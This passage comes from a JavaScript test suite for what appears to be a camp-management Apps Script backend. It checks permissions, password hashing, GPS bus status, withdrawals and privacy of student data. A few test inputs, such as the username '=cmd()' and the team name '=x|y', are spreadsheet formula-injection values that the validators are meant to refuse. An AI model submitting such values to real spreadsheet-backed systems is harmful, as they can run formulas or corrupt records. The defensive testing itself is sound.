r=post({action:'annStatus',token:tm,id:a2,status:'archived'});r=post({action:'feed',key:fk});assert(r.announcements.length===0,'archived announcement leaves the feed');
assert(!JSON.stringify(post({action:'feed',key:fk})).match(/9999000|أحمد|ربو/),'feed has no student data');
assert(book.AuditLog.rows.some(x=>x[2]==='RESULT_PUBLISHED'),'audit: results published');
// lost and found: photo + short text, shown on the big screen until handed over
{post({action:'createUser',token:T,username:'lostsec',password:'sc-12345',fullName:'سكرتارية',role:'supervisor',permissions:['lostfound'],committees:[]});
 const ts=post({action:'login',username:'lostsec',password:'sc-12345'}).token;
 const IMG='data:image/jpeg;base64,'+'A'.repeat(60000), TH='data:image/jpeg;base64,'+'B'.repeat(3000);
 let q=post({action:'lostAdd',token:t1,img:IMG,thumb:TH});assert(!q.success,'a supervisor cannot add lost items');
 q=post({action:'lostAdd',token:ts,img:'x',thumb:TH});assert(!q.success,'a bad picture is refused');
 q=post({action:'lostAdd',token:ts,img:'data:image/jpeg;base64,'+'A'.repeat(120000),thumb:TH});assert(!q.success,'a too big picture is refused');
 q=post({action:'lostAdd',token:ts,img:IMG,thumb:TH,desc:'زجاجة ماء زرقاء',clientId:'l1'});assert(q.success,'item added');const l1=q.id;
 q=post({action:'lostAdd',token:ts,img:IMG,thumb:TH,desc:'x',clientId:'l1'});assert(q.repeated,'a retry does not add it twice');
 q=post({action:'lostAdd',token:ts,img:IMG,thumb:TH});const l2=q.id;assert(q.success,'an item without text is fine (the photo is enough)');
 q=post({action:'lostList',token:ts});assert(q.success&&q.items.length===2&&q.items[0].id===l2&&q.items[1].desc==='زجاجة ماء زرقاء'&&q.items[0].thumb===TH,'the secretariat list: newest first, with thumbnails');
 assert(!JSON.stringify(q).includes('AAAAAAAAAA'),'the list does not carry the full pictures');
 q=post({action:'lostList',token:t1});assert(!q.success,'a supervisor cannot read the list');
 let f=post({action:'feed',key:fk});assert(f.lost.length===2&&f.lost[0].id===l2&&!JSON.stringify(f.lost).includes('AAAA'),'the feed lists open items without pictures');
 q=post({action:'lostImage',key:fk,id:l1});assert(q.success&&q.img===IMG,'the big screen fetches the picture with the feed key (both cells joined)');
 q=post({action:'lostImage',key:'bad',id:l1});assert(!q.success,'a wrong key gets no picture');
 q=post({action:'lostImage',token:ts,id:l1});assert(q.success&&q.img===IMG,'the secretariat can see it too');
 q=post({action:'lostFlash',token:ts,id:l1});assert(q.success,'show now');f=post({action:'feed',key:fk});assert(f.lostFlash&&f.lostFlash.id===l1&&!!f.lostFlash.at,'the feed carries the show-now request');
 q=post({action:'lostReturn',token:ts,id:l1});assert(q.success,'handed over');f=post({action:'feed',key:fk});assert(f.lost.length===1&&f.lost[0].id===l2&&!f.lostFlash,'a handed-over item leaves the screen (and its show-now)');
 q=post({action:'lostReturn',token:ts,id:l1});assert(!q.success,'handing over twice is refused');
 q=post({action:'lostList',token:ts});assert(q.returned===1&&q.items.length===1,'the list keeps only open items; handed-over ones are counted');}
// ---- display screen: prayer times typed by the committee, team totals, new kinds
r=post({action:'prayerSave',token:t1,date:'2026-12-28',times:{fajr:'05:28'}});assert(!r.success,'supervisor cannot set prayer times');
r=post({action:'prayerSave',token:tm,date:'2026-12-28',times:{fajr:'25:00'}});assert(!r.success,'bad time rejected (nothing valid)');
r=post({action:'prayerSave',token:tm,date:'2026-12-28',times:{fajr:'05:28',dhuhr:'12:10',maghrib:'17:30'},iqamaMinutes:20});assert(r.success,'committee saves fajr/dhuhr/maghrib');
r=post({action:'prayerSave',token:tm,date:'2026-12-28',times:{fajr:'05:29',dhuhr:'12:10',maghrib:'17:30'}});assert(r.success,'same day saved again (update, no duplicate)');
r=post({action:'prayerList',token:tm});assert(r.prayers['2026-12-28'].fajr==='05:29'&&!r.prayers['2026-12-28'].asr&&r.iqamaMinutes===20,'prayer list: updated, empty ones left out, iqama minutes');
r=post({action:'annSave',token:tm,title:'تجمّع الجميع في الساحة',kind:'urgent',audience:'public'});assert(r.success,'urgent message kind accepted');
r=post({action:'annSave',token:tm,title:'x y z',kind:'hack'});assert(!r.success,'unknown kind rejected');
r=post({action:'resSave',token:tm,competition:'مسابقة ثقافية',team:'الأزرق',points:15});post({action:'resStatus',token:tv,id:r.id,status:'published'});
r=post({action:'annSave',token:tm,title:'الحفل الختامي',kind:'finale'});assert(!r.success,'finale needs a date like an event');
r=post({action:'annSave',token:tm,title:'الحفل الختامي',kind:'finale',startsAt:'2026-12-30T19:00:00Z'});assert(r.success,'finale accepted');
r=post({action:'displayTheme',token:t1,theme:'night'});assert(!r.success,'supervisor cannot change the display theme');
r=post({action:'displayTheme',token:tm,theme:'disco'});assert(!r.success,'unknown theme rejected');
r=post({action:'feed',key:fk});assert(r.displayTheme==='auto','theme is automatic by default');
r=post({action:'displayTheme',token:tm,theme:'jumuah'});assert(r.success&&post({action:'feed',key:fk}).displayTheme==='jumuah','committee pins a theme');
r=post({action:'feed',key:fk});assert(r.prayers['2026-12-28'].maghrib==='17:30'&&r.iqamaMinutes===20&&r.totals[0].team==='الأزرق'&&r.totals[0].points===45&&r.campDays===4,'feed: prayers, iqama, team totals');
// ---- media page: team list, one competition in one request (places from the points), corrections, the day "reviewed" mark
{let q=post({action:'teamsSave',token:t1,teams:['أ']});assert(!q.success,'a supervisor cannot set the teams');
 q=post({action:'teamsSave',token:tm,teams:[' الصقور ','النسور','الصقور','','=x|y']});assert(q.success&&q.teams.join()==='الصقور,النسور,=x y','teams saved: trimmed, no repeats, no separator');
 assert(post({action:'mediaList',token:tm}).teams.length===3,'the media list carries the teams');
 q=post({action:'resSaveBatch',token:tm,competition:'شد الحبل',rows:[{team:'الصقور',points:10},{team:'الصقور',points:5}]});assert(!q.success,'a team twice is refused');
 q=post({action:'resSaveBatch',token:tm,competition:'شد الحبل',rows:[{team:'الصقور',points:''}]});assert(!q.success,'no points at all is refused');
 q=post({action:'resSaveBatch',token:tm,competition:'شد الحبل',rows:[{team:'الصقور',points:10}],publish:true});assert(!q.success&&q.code==='NEEDS_VERIFY','publishing the batch needs verify');
 q=post({action:'resSaveBatch',token:tm,competition:'شد الحبل',rows:[{team:'الصقور',points:10},{team:'النسور',points:30},{team:'الذئاب',points:10},{team:'البوم',points:''}],clientId:'b1'});
 assert(q.success&&q.saved===3&&!q.published,'batch saved as drafts (an empty team is skipped)');
 const tug=()=>post({action:'mediaList',token:tm}).results.filter(x=>x.competition==='شد الحبل'&&x.status!=='archived');
 let g=tug();assert(g.length===3&&g.find(x=>x.team==='النسور').place===1&&g.find(x=>x.team==='الصقور').place===2&&g.find(x=>x.team==='الذئاب').place===2,'places from the points: ties share a place');
 q=post({action:'resSaveBatch',token:tm,competition:'شد الحبل',rows:[{team:'الصقور',points:10}],clientId:'b1'});assert(q.repeated&&tug().length===3,'batch retry does not add rows');
 q=post({action:'resSaveBatch',token:tv,competition:'شد الحبل',rows:[{team:'الصقور',points:40},{team:'النسور',points:30}],replace:true,publish:true});
 assert(q.success&&q.archived===3&&q.published,'a correction archives the old rows and the verifier publishes at once');
 g=tug();assert(g.length===2&&g.every(x=>x.status==='published')&&g.find(x=>x.team==='الصقور').place===1,'only the corrected rows remain');
 const fd=post({action:'feed',key:fk});assert(fd.results.some(x=>x.competition==='شد الحبل'&&x.rows[0].team==='الصقور'),'the corrected result is on the screen');
 post({action:'resStatus',token:tv,ids:g.map(x=>x.id),status:'archived'});
 q=post({action:'programReview',token:t1,date:'2026-12-31'});assert(!q.success,'a supervisor cannot mark a day reviewed');
 q=post({action:'programReview',token:tm,date:'31-12'});assert(!q.success,'a bad date is refused');
 q=post({action:'programReview',token:tm,date:'2026-12-31'});let pl=post({action:'programList',token:tm});assert(q.success&&pl.reviewed['2026-12-31'].by==='med','day marked reviewed, with who');
 q=post({action:'programReview',token:tm,date:'2026-12-31',reviewed:false});pl=post({action:'programList',token:tm});assert(!pl.reviewed['2026-12-31'],'the mark can be removed');}

// ---- password policy + profile edit
r=post({action:'createUser',token:T,username:'weak',password:'12345',fullName:'ضعيف',role:'supervisor',permissions:['checkin'],committees:[]});assert(!r.success&&r.code==='WEAK_PASSWORD','short password refused on create');
r=post({action:'resetPassword',token:T,targetUsername:'tmp1',newPassword:'abc'});assert(!r.success&&r.code==='WEAK_PASSWORD','short password refused on reset');
r=post({action:'updateUserProfile',token:T,targetUsername:'tmp1',fullName:'مشرف معدّل'});assert(r.success&&book.Users.rows.some(x=>x[0]==='tmp1'&&x[3]==='مشرف معدّل'),'admin renames a user from the app');
r=post({action:'updateUserProfile',token:T,targetUsername:'tmp1',fullName:'x'});assert(!r.success,'empty name refused');
r=post({action:'updateUserProfile',token:t1,targetUsername:'tmp1',fullName:'محاولة'});assert(!r.success,'supervisor cannot rename users');
r=post({action:'updateUserAccess',token:T,targetUsername:'tmp1',permissions:['checkin','custody'],committees:[]});
r=post({action:'login',username:'tmp1',password:'p9-12345'});assert(r.success&&r.permissions.includes('custody'),'ticked permission is effective on next login');
// ---- legacy slow hash is upgraded on first good login
post({action:'createUser',token:T,username:'old1',password:'oldpass-12345',fullName:'قديم',role:'supervisor',permissions:['checkin'],assignedBus:'1',committees:[]});
{const row=book.Users.rows.find(x=>x[0]==='old1');const salt=Buffer.from(row[2],'base64');
 const legacy=run('(function(p,s){return bytesToHex_(pbkdf2_(p,s,LEGACY_PBKDF2_ITERATIONS,HASH_OUTPUT_BYTES));})')('oldpass-12345',[...salt].map(x=>x));
 row[1]=legacy;assert(!row[1].includes('$'),'old account simulated with a legacy hash');
 r=post({action:'login',username:'old1',password:'oldpass-12345'});assert(r.success,'legacy account can still log in');
 assert(row[1].startsWith('p$1000$'),'legacy hash upgraded to the current (peppered) format');
 r=post({action:'login',username:'old1',password:'oldpass-12345'});assert(r.success,'upgraded account logs in again');
 // the 1000-iteration format without pepper (accounts made before the pepper) also signs in and is upgraded
 const mid=run('(function(p,s){return "1000$"+bytesToHex_(pbkdf2_(p,s,1000,HASH_OUTPUT_BYTES));})')('oldpass-12345',[...Buffer.from(row[2],'base64')]);
 row[1]=mid;for(const k of Object.keys(cache))delete cache[k];
 r=post({action:'login',username:'old1',password:'oldpass-12345'});assert(r.success&&row[1].startsWith('p$1000$'),'unpeppered 1000$ hash signs in and is upgraded');
 r=post({action:'login',username:'old1',password:'wrong-12345'});assert(!r.success,'wrong password still refused after the upgrade');
 assert(run('(function(r){return verifyPassword_("oldpass-12345",r[2],r[1]);})')(row),'peppered hash verifies with the pepper');
 r=post({action:'login',username:'old1',password:'wrong-pass-1'});assert(!r.success,'wrong password still refused after upgrade');}
// ---- editor recovery function exists and refuses the placeholder
{let threw=false;try{run('ADMIN_resetPassword')();}catch(e){threw=true;}assert(threw,'ADMIN_resetPassword refuses the placeholder password');}
// ---- secure salt, pepper, username format
{const a=run('hashPassword_')('same-pass-1'),b=run('hashPassword_')('same-pass-1');assert(a.saltB64!==b.saltB64&&a.hashHex!==b.hashHex&&/^p\$1000\$[0-9a-f]{64}$/.test(a.hashHex),'same password: different salt and hash; current format');
 assert(run('(function(){var x=randomBytes_(40);return x.length===40&&x.every(function(v){return v>=0&&v<256;});})')(),'secure random bytes');
 const props=run('PropertiesService').getScriptProperties(),pep=props.getProperty('PW_PEPPER');assert(!!pep&&pep.length>=40,'pepper kept in Script Properties');
 props.setProperty('PW_PEPPER','another-pepper-'+pep);assert(!run('verifyPassword_')('same-pass-1',a.saltB64,a.hashHex),'without the right pepper the hash cannot be checked');
 props.setProperty('PW_PEPPER',pep);assert(run('verifyPassword_')('same-pass-1',a.saltB64,a.hashHex),'with the pepper it verifies');}
for(const [u,ok] of [['=cmd()',false],['ab c',false],['a',false],['x'.repeat(31),false],['+966',false],['@me',false],['أحمد.س',true],['sup_10',true]]){
 r=post({action:'createUser',token:T,username:u,password:'abcd-12345',fullName:'فحص',role:'supervisor',permissions:['checkin'],assignedBus:'',committees:[]});
 assert(!!r.success===ok,'username format '+JSON.stringify(u)+(ok?' accepted':' refused'));}
book.Bus.rows.push(['6','طالب ت1','1','3001','أزرق','99990009','','','']);book.Bus.rows.push(['6','طالب ت2','1','3002','أحمر','99990010','','','']);for(const k of Object.keys(cache))delete cache[k];
// ---- undo policy: supervisor = last own record within 2 minutes; 'undo' permission = any student, any time
post({action:'createUser',token:T,username:'u1',password:'u1-12345',fullName:'مشرف تراجع',role:'supervisor',permissions:['checkin'],assignedBus:'1',committees:[]});
post({action:'createUser',token:T,username:'gen',password:'gen-12345',fullName:'مشرف عام',role:'supervisor',permissions:['checkin','undo','allbuses'],assignedBus:'1',committees:[]});
const tu1=post({action:'login',username:'u1',password:'u1-12345'}).token, tgen=post({action:'login',username:'gen',password:'gen-12345'}).token;
r=post({action:'scan',token:tu1,studentId:'3001',op:'board'});assert(r.success,'u1 boards a student');
{const row=book.Scans.rows.filter(x=>x[1]==='3001'&&x[2]==='board').pop();row[0]=new Date(Date.now()-30e3);}
r=post({action:'scan',token:tu1,studentId:'3002',op:'board'});assert(r.success,'u1 boards another');
r=post({action:'scan',token:tu1,studentId:'3001',op:'undo'});assert(!r.success&&r.code==='NOT_LAST','supervisor cannot undo an older record (only the last)');
r=post({action:'scan',token:tu1,studentId:'3002',op:'undo'});assert(r.success,'supervisor undoes his last record');
r=post({action:'scan',token:tu1,studentId:'3002',op:'board'});
{const row=book.Scans.rows.filter(x=>x[1]==='3002'&&x[2]==='board').pop();row[0]=new Date(Date.now()-3*60e3);}
r=post({action:'scan',token:tu1,studentId:'3002',op:'undo'});assert(!r.success&&r.code==='UNDO_EXPIRED','supervisor cannot undo after 2 minutes');
r=post({action:'scan',token:tgen,studentId:'3002',op:'undo'});assert(r.success,"holder of 'undo' undoes any student, any time");
r=post({action:'scan',token:tgen,studentId:'3001',op:'undo'});assert(r.success,"holder of 'undo' undoes an older record too");
// ---- automatic 'onway' status from movement (no manual departure button needed)
post({action:'createUser',token:T,username:'mv',password:'mv-12345',fullName:'متحرك',role:'supervisor',permissions:['checkin'],assignedBus:'2',committees:[]});
const tmv=post({action:'login',username:'mv',password:'mv-12345'}).token;
r=post({action:'busStatus',token:tmv,lat:23.5800,lng:58.4000,acc:10});assert(r.success,'bus 2 first position');
{const row=book.BusLive.rows.find(x=>x[0]==='2');assert(row[1]==='boarding','status starts as boarding (no manual action)');row[5]=new Date(Date.now()-30e3);}
r=post({action:'busStatus',token:tmv,lat:23.5800,lng:58.4005,acc:10});
{const row=book.BusLive.rows.find(x=>x[0]==='2');assert(row[1]==='boarding','tiny movement (~5 m in 30 s) does not change status');row[5]=new Date(Date.now()-30e3);}
const bl=()=>{const row=book.BusLive.rows.find(x=>x[0]==='2');const h=book.BusLive.rows[0];return {row,h,get:n=>row[h.indexOf(n)]};};
{const x=bl();assert(x.get('OriginLat')===23.58,'the first good fix is kept as the place where the bus gathered');}
r=post({action:'busStatus',token:tmv,lat:23.5850,lng:58.4000,acc:10});
{const x=bl();assert(x.get('Status')==='boarding','one far fix (~550 m) is not a departure (a position jump)');x.row[5]=new Date(Date.now()-30e3);}
r=post({action:'busStatus',token:tmv,lat:23.5950,lng:58.4000,acc:300});r=post({action:'busStatus',token:tmv,lat:23.5960,lng:58.4000,acc:300});
{const x=bl();assert(x.get('Status')==='boarding','weak fixes (error radius 300 m) never decide anything');}
r=post({action:'busStatus',token:tmv,lat:23.5860,lng:58.4000,acc:10});
{const x=bl();assert(x.get('Status')==='boarding','a good fix right after a weak one is not enough');}
r=post({action:'busStatus',token:tmv,lat:23.5865,lng:58.4000,acc:10});
{const x=bl();assert(x.get('Status')==='departed'&&x.get('DepartAuto')===true&&!!x.get('DepartedAt'),'two good fixes more than 500 m from the gathering place = departed (seen by GPS, not confirmed)');assert(x.get('DepartMissing')===post({action:'busState',token:tmv}).missing.length,'the number still missing at that moment is kept');}
r=post({action:'leaderSummary',token:tl});assert(r.alerts.some(a=>a.type==='auto_depart'&&a.bus==='2'),'leader is told: the bus left without the supervisor pressing the button');
r=post({action:'busStatus',token:tmv,status:'departed'});assert(r.success&&r.trip.status==='departed'&&r.trip.auto===false,'the supervisor confirms with the button after GPS saw it: no longer automatic');
r=post({action:'leaderSummary',token:tl});assert(!r.alerts.some(a=>a.type==='auto_depart'&&a.bus==='2'),'confirmed: the warning goes away');
// looking at the trip state without a position creates no row (it would look like a lost signal)
book.Bus.rows.push(['5','ط8001','8','8001','أخضر','99990301','']);for(const k of Object.keys(cache))delete cache[k];
post({action:'createUser',token:T,username:'lk',password:'lk-12345',fullName:'مشاهد',role:'supervisor',permissions:['checkin'],assignedBus:'8',committees:[]});
{const tlk=post({action:'login',username:'lk',password:'lk-12345'}).token,n0=book.BusLive.rows.length;r=post({action:'busStatus',token:tlk});assert(r.success&&r.trip&&r.trip.status==='boarding'&&book.BusLive.rows.length===n0,'only looking: no row is created, the state is returned');}
// ---- the supervisor's button (bus 6) and the undo
book.Bus.rows.push(['5','ط6001','6','6001','أخضر','99996001','']);for(const k of Object.keys(cache))delete cache[k];
post({action:'createUser',token:T,username:'bt',password:'bt-12345',fullName:'زر الانطلاق',role:'supervisor',permissions:['checkin'],assignedBus:'6',committees:[]});
const tbt=post({action:'login',username:'bt',password:'bt-12345'}).token;
r=post({action:'busStatus',token:tbt,lat:23.5,lng:58.2,acc:10});{const row=book.BusLive.rows.find(x=>x[0]==='6'),h=book.BusLive.rows[0];assert(row[h.indexOf('Status')]==='boarding','bus 6: boarding at first');}
r=post({action:'busStatus',token:tbt,status:'departed'});
{const row=book.BusLive.rows.find(x=>x[0]==='6'),h=book.BusLive.rows[0];assert(r.success&&row[h.indexOf('Status')]==='departed'&&row[h.indexOf('DepartAuto')]===false&&!!row[h.indexOf('DepartedAt')]&&row[h.indexOf('DepartMissing')]===post({action:'busState',token:tbt}).missing.length,'the button: departed, time and the number still missing kept');
 const t0=+new Date(row[h.indexOf('DepartedAt')]);r=post({action:'busStatus',token:tbt,status:'departed'});assert(+new Date(row[h.indexOf('DepartedAt')])===t0,'pressing twice keeps the first time');}
r=post({action:'busStatus',token:tbt,status:'boarding'});{const row=book.BusLive.rows.find(x=>x[0]==='6'),h=book.BusLive.rows[0];assert(row[h.indexOf('Status')]==='boarding'&&row[h.indexOf('DepartedAt')]==='','undo: back to boarding');}
r=post({action:'busStatus',token:tbt,status:'departed'});

r=post({action:'scan',token:tgen,studentId:'2001',op:'undo'});assert(r.success,'general supervisor undoes a bus-2 student');
r=post({action:'leaderSummary',token:tl});assert(r.alerts.some(a=>a.type==='missing'&&a.bus==='2'&&a.missing===1),'alert: bus is moving while a student is not checked in');
// ---- speed caches: users cache is cleared by our own writes; leader summary cache is cleared by any write
r=post({action:'leaderSummary',token:tl});const b1=r.boarded;
post({action:'scan',token:tgen,studentId:'3002',op:'board'});
r=post({action:'leaderSummary',token:tl});assert(r.boarded===b1+1,'leader summary is refreshed right after a write (cache cleared)');
post({action:'setUserActive',token:T,targetUsername:'u1',active:false});
r=post({action:'busState',token:tu1});assert(!r.success&&r.code==='ACCOUNT_DISABLED','disabling a user applies at once (users cache cleared)');
post({action:'setUserActive',token:T,targetUsername:'u1',active:true});
r=post({action:'busState',token:tu1});assert(r.success,'re-enabling applies at once');
post({action:'updateUserAccess',token:T,targetUsername:'u1',permissions:['print'],committees:[]});
r=post({action:'busState',token:tu1});assert(!r.success,'permission change applies at once (checkin removed)');
// ---- usernames are not case-sensitive
r=post({action:'login',username:'  ADMIN  ',password:'pw-12345'});assert(r.success,'login ignores case and surrounding spaces in the username');
r=post({action:'createUser',token:T,username:'SUP1',password:'dup-12345',fullName:'مكرر',role:'supervisor',permissions:['checkin'],committees:[]});assert(!r.success,'cannot create a username that differs only by case');
// ---- leaderAll: one round trip for the whole leader screen
r=post({action:'leaderAll',token:tl});assert(r.success&&r.summary&&r.summary.total>0&&Array.isArray(r.buses)&&Array.isArray(r.cases),'leaderAll returns summary + buses + cases');
r=post({action:'leaderAll',token:t1});assert(!r.success,'supervisor cannot use leaderAll');
post({action:'createUser',token:T,username:'mapper',password:'map-12345',fullName:'خريطة',role:'x',permissions:['livemap'],committees:[]});
{const tmap=post({action:'login',username:'mapper',password:'map-12345'}).token;r=post({action:'leaderAll',token:tmap});assert(r.success&&!r.summary&&Array.isArray(r.buses)&&!r.cases,'livemap-only user gets the map data only (no numbers, no cases)');}
// ---- leader extras: camp location, auto-arrival, speed, supervisor phone, missing names, committees
run('SETUP_createTabs')();for(const k of Object.keys(cache))delete cache[k];
assert(book.Users.rows[0].includes('Phone')&&book.BusLive.rows[0].includes('Speed'),'setup adds Users.Phone and BusLive.Speed');
r=post({action:'setCampLocation',token:tl,lat:23.6,lng:58.5});assert(!r.success,'leader without manage cannot set the camp location');
r=post({action:'setCampLocation',token:T,lat:23.6,lng:58.5});assert(r.success,'admin sets the camp location');
r=post({action:'setCampLocation',token:T,lat:'x',lng:1});assert(!r.success,'invalid location rejected');
r=post({action:'updateUserProfile',token:T,targetUsername:'mv',fullName:'متحرك',phone:'+968 9123-4567'});assert(r.success,'supervisor phone saved');
r=post({action:'listUsers',token:T});assert(r.users.find(x=>x.username==='mv').phone==='+96891234567','phone stored cleaned');
{const row=book.BusLive.rows.find(x=>x[0]==='2');row[5]=new Date(Date.now()-30e3);}
r=post({action:'busStatus',token:tmv,lat:23.6010,lng:58.5000,acc:10});
{const row=book.BusLive.rows.find(x=>x[0]==='2');const h=book.BusLive.rows[0];assert(row[h.indexOf('Status')]==='arrived','bus inside the camp area is marked arrived automatically');assert(Number(row[h.indexOf('Speed')])>0,'speed stored');}
// ---- a trip that STARTS at the camp (the way home) must not "arrive" the moment it leaves
book.Bus.rows.push(['5','ط7001x','7','7001x','أخضر','99997001x','']);for(const k of Object.keys(cache))delete cache[k];
post({action:'createUser',token:T,username:'hm',password:'hm-12345',fullName:'رحلة العودة',role:'supervisor',permissions:['checkin'],assignedBus:'7',committees:[]});
const thm=post({action:'login',username:'hm',password:'hm-12345'}).token;
r=post({action:'busStatus',token:thm,lat:23.6005,lng:58.5005,acc:10});
{const row=book.BusLive.rows.find(x=>x[0]==='7'),h=book.BusLive.rows[0];assert(row[h.indexOf('Status')]==='boarding','bus gathering inside the camp area is not "arrived" (the trip starts here)');}
r=post({action:'busStatus',token:thm,status:'departed'});r=post({action:'busStatus',token:thm,lat:23.6010,lng:58.5008,acc:10});
{const row=book.BusLive.rows.find(x=>x[0]==='7'),h=book.BusLive.rows[0];assert(row[h.indexOf('Status')]==='departed','a trip that started at the camp stays departed while still near it');}
r=post({action:'leaderAll',token:tl});
assert(r.camp&&r.camp.lat===23.6,'leaderAll returns camp location');
assert(r.extra&&r.extra.missingByBus['1']&&r.extra.missingByBus['1'].length>=1&&r.extra.missingByBus['1'][0].name,'leaderAll: names still missing per bus');
assert(r.extra.supervisors['2'].some(x=>x.phone==='+96891234567'),'leaderAll: supervisor phone per bus');
assert(Array.isArray(r.extra.byTeam)&&r.extra.byTeam[0].total>0,'leaderAll: headcount per team');
assert(typeof r.extra.committees.meals==='number'&&'medOpen' in r.extra.committees&&'phones' in r.extra.committees,'leaderAll: committees in numbers');
assert(!JSON.stringify(r.extra.committees).match(/صداع|ربو/),'committees contain NO medical details');
assert(Array.isArray(r.extra.feed)&&r.extra.feed.length>0&&r.extra.feed[0].name,'leaderAll: activity feed with names');
assert(!JSON.stringify(r).includes('9999000'),'leaderAll has no student phone numbers');
assert(r.canSetCamp===false,'leader (no manage) cannot set camp');
r=post({action:'leaderAll',token:T});assert(r.canSetCamp===true,'admin can set camp');
// ---- re-admit a student whose withdrawal was closed by mistake
r=post({action:'scan',token:tgen,studentId:'3001',op:'board'});
r=post({action:'withdrawStart',token:ts,studentId:'3001',guardian:'والد الطالب',reason:'ظرف'});const wr=r.id;
r=post({action:'withdrawReopen',token:ts,id:wr});assert(!r.success&&r.code==='NOT_CLOSED','cannot re-admit while the withdrawal is still open');
r=post({action:'withdrawClose',token:ts,id:wr});assert(r.success,'withdrawal closed');
r=post({action:'roster',token:tgen,bus:'1'});assert(r.students.find(x=>x.id==='3001').state==='withdrawn','student shows as withdrawn');
r=post({action:'withdrawReopen',token:t1,id:wr});assert(!r.success,'supervisor cannot re-admit');
r=post({action:'withdrawReopen',token:ts,id:wr});assert(r.success,'secretariat re-admits the student');
r=post({action:'roster',token:tgen,bus:'1'});assert(r.students.find(x=>x.id==='3001').state==='boarded','student is back to BOARDED (his state before the withdrawal)');
r=post({action:'withdrawReopen',token:ts,id:wr});assert(!r.success,'cannot re-admit twice');
r=post({action:'scan',token:tgen,studentId:'3001',op:'undo'});assert(r.success,'normal flow works again after re-admission');
r=post({action:'withdrawList',token:ts});assert(r.withdrawals.some(x=>x.id===wr&&x.status==='reversed'),'withdrawal kept in the list as reversed');
assert(book.AuditLog.rows.some(x=>x[2]==='WITHDRAW_REVERSED'),'audit: withdrawal reversed');
r=post({action:'history',token:tl,studentId:'3001'});assert(r.events.some(e=>e.kind==='readmit'),'history shows the re-admission');
// ---- leader sees the withdrawals list (no reasons)
r=post({action:'withdrawStart',token:ts,studentId:'3002',guardian:'والد 3002',reason:'سبب خاص جداً'});
r=post({action:'leaderAll',token:tl});assert(r.extra.withdrawals.some(w=>w.guardian==='والد 3002'&&w.status==='open'),'leader sees open withdrawals with the receiver name');
assert(!JSON.stringify(r.extra.withdrawals).includes('سبب خاص جداً'),'the private reason is NOT shown to the leader');
// ---- gate screen for the scouts: the secretariat approves, the scouts confirm the exit
post({action:'createUser',token:T,username:'scout1',password:'sc-12345',fullName:'كشاف',role:'scout',permissions:['gate'],committees:[]});
const tsc=post({action:'login',username:'scout1',password:'sc-12345'}).token;
r=post({action:'gateList',token:t1});assert(!r.success,'supervisor cannot use the gate screen');
r=post({action:'gateList',token:tsc});assert(r.success&&Array.isArray(r.waiting),'scout opens the gate list');
r=post({action:'withdrawStart',token:tsc,studentId:'3001',guardian:'x',reason:'y'});assert(!r.success,'scout CANNOT approve (open) a withdrawal: only the secretariat');
r=post({action:'gateCheck',token:tsc,q:'3001'});assert(r.success&&r.results[0].exit==='none','gate check: no permission to leave -> "none"');
r=post({action:'withdrawStart',token:ts,studentId:'3001',guardian:'والد 3001',reason:'سبب سري للغاية'});const gw=r.id;
r=post({action:'gateCheck',token:tsc,q:'3001'});assert(r.results[0].exit==='approved'&&r.results[0].wid===gw&&r.results[0].guardian==='والد 3001','gate check: approved by the secretariat');
r=post({action:'gateList',token:tsc});assert(r.waiting.some(x=>x.wid===gw&&x.name&&x.guardian==='والد 3001'),'approved exit is waiting at the gate');
assert(!JSON.stringify(r).includes('سبب سري للغاية')&&!JSON.stringify(r).includes('9999000'),'the gate sees NO reason and NO phone numbers');
r=post({action:'gateConfirm',token:tsc,id:gw});assert(r.success,'scout confirms the exit');
r=post({action:'gateConfirm',token:tsc,id:gw});assert(!r.success&&r.code==='NOT_OPEN','cannot confirm twice');
r=post({action:'gateCheck',token:tsc,q:'3001'});assert(r.results[0].exit==='exited','after the exit the check says "exited"');
r=post({action:'roster',token:tgen,bus:'1'});assert(r.students.find(x=>x.id==='3001').state==='withdrawn','the student is now WITHDRAWN in the lists');
r=post({action:'gateList',token:tsc});assert(r.exited.some(x=>x.wid===gw&&x.exitedBy==='scout1'),'exit recorded with the scout name');
assert(book.AuditLog.rows.some(x=>x[2]==='GATE_EXIT'&&x[1]==='scout1'),'audit: gate exit by the scout');
// ---- age from a birth date (only the age leaves the server)
{const N=Date.UTC(2026,11,30,8,0),ag=v=>run('ageFromDob_')(v,N);
 assert(ag('2012-05-17')==='14'&&ag('17/05/2012')==='14'&&ag('05/17/2012')==='14'&&ag('١٧-٥-٢٠١٢')==='14','birth dates in several written forms give 14');
 assert(ag('2012-12-30')==='14'&&ag('2012-12-31')==='13','the birthday itself counts; the day before it does not');
 assert(ag('2026-12-31')===''&&ag('')===''&&ag('xx')===''&&ag('1980-01-01')==='','future, empty, unreadable and unlikely dates give nothing');
 assert(run('ageFromDob_')(new Date(2012,4,17),N)==='14','a real date cell works too');}
// ---- weather card: fetched once, cached, never blocks; the last good copy is kept if the service fails
{fetchLog.length=0;delete cache.weather_v1;let w=post({action:'weather',token:T});assert(w.success&&w.weather.days.length===16&&w.weather.days[0].tmax===27&&w.weather.days[7].rain===60,'weather: 16 days with rounded numbers');
 w=post({action:'weather',token:T});assert(fetchLog.length===1,'weather: the second call comes from the cache (one fetch only)');
 delete cache.weather_v1;fetchFail=true;w=post({action:'weather',token:T});assert(w.success&&w.weather&&w.weather.old===true,'weather: service down -> the last good copy, marked old');
 delete cache.weather_v1;delete props.WeatherLast;w=post({action:'weather',token:T});assert(w.success&&w.weather===null,'weather: no copy at all -> null, the screen still works');fetchFail=false;delete cache.weather_v1;
 assert(!post({action:'weather',token:post({action:'login',username:'sup1',password:'p1-12345'}).token}).success,'a bus supervisor cannot read the leader weather');
 const lx=post({action:'leaderAll',token:T});assert(Array.isArray(lx.extra.stageBars)&&Array.isArray(lx.extra.medByDay),'leader: stage bars and clinic visits per day (numbers only)');
 assert(lx.extra.medByDay.every(x=>/^\d{4}-\d\d-\d\d$/.test(x.day)&&typeof x.count==='number'&&Object.keys(x).length===2),'clinic per day carries only a date and a count');}
// ---- doctor's "no objection" -> secretariat -> gate (the doctor never sends to the gate directly)
{book.Bus.rows.push(['6','طالب طبي1','1','3003','أزرق','99990011','','','']);book.Bus.rows.push(['6','طالب طبي2','1','3004','أحمر','99990012','','','']);for(const k of Object.keys(cache))delete cache[k];
 let q=post({action:'medClearCreate',token:ts,studentId:'3003',note:'x'});assert(!q.success,'custody (secretariat) cannot create a doctor clearance');
 q=post({action:'medClearCreate',token:tsc,studentId:'3003',note:'x'});assert(!q.success,'the gate cannot create one');
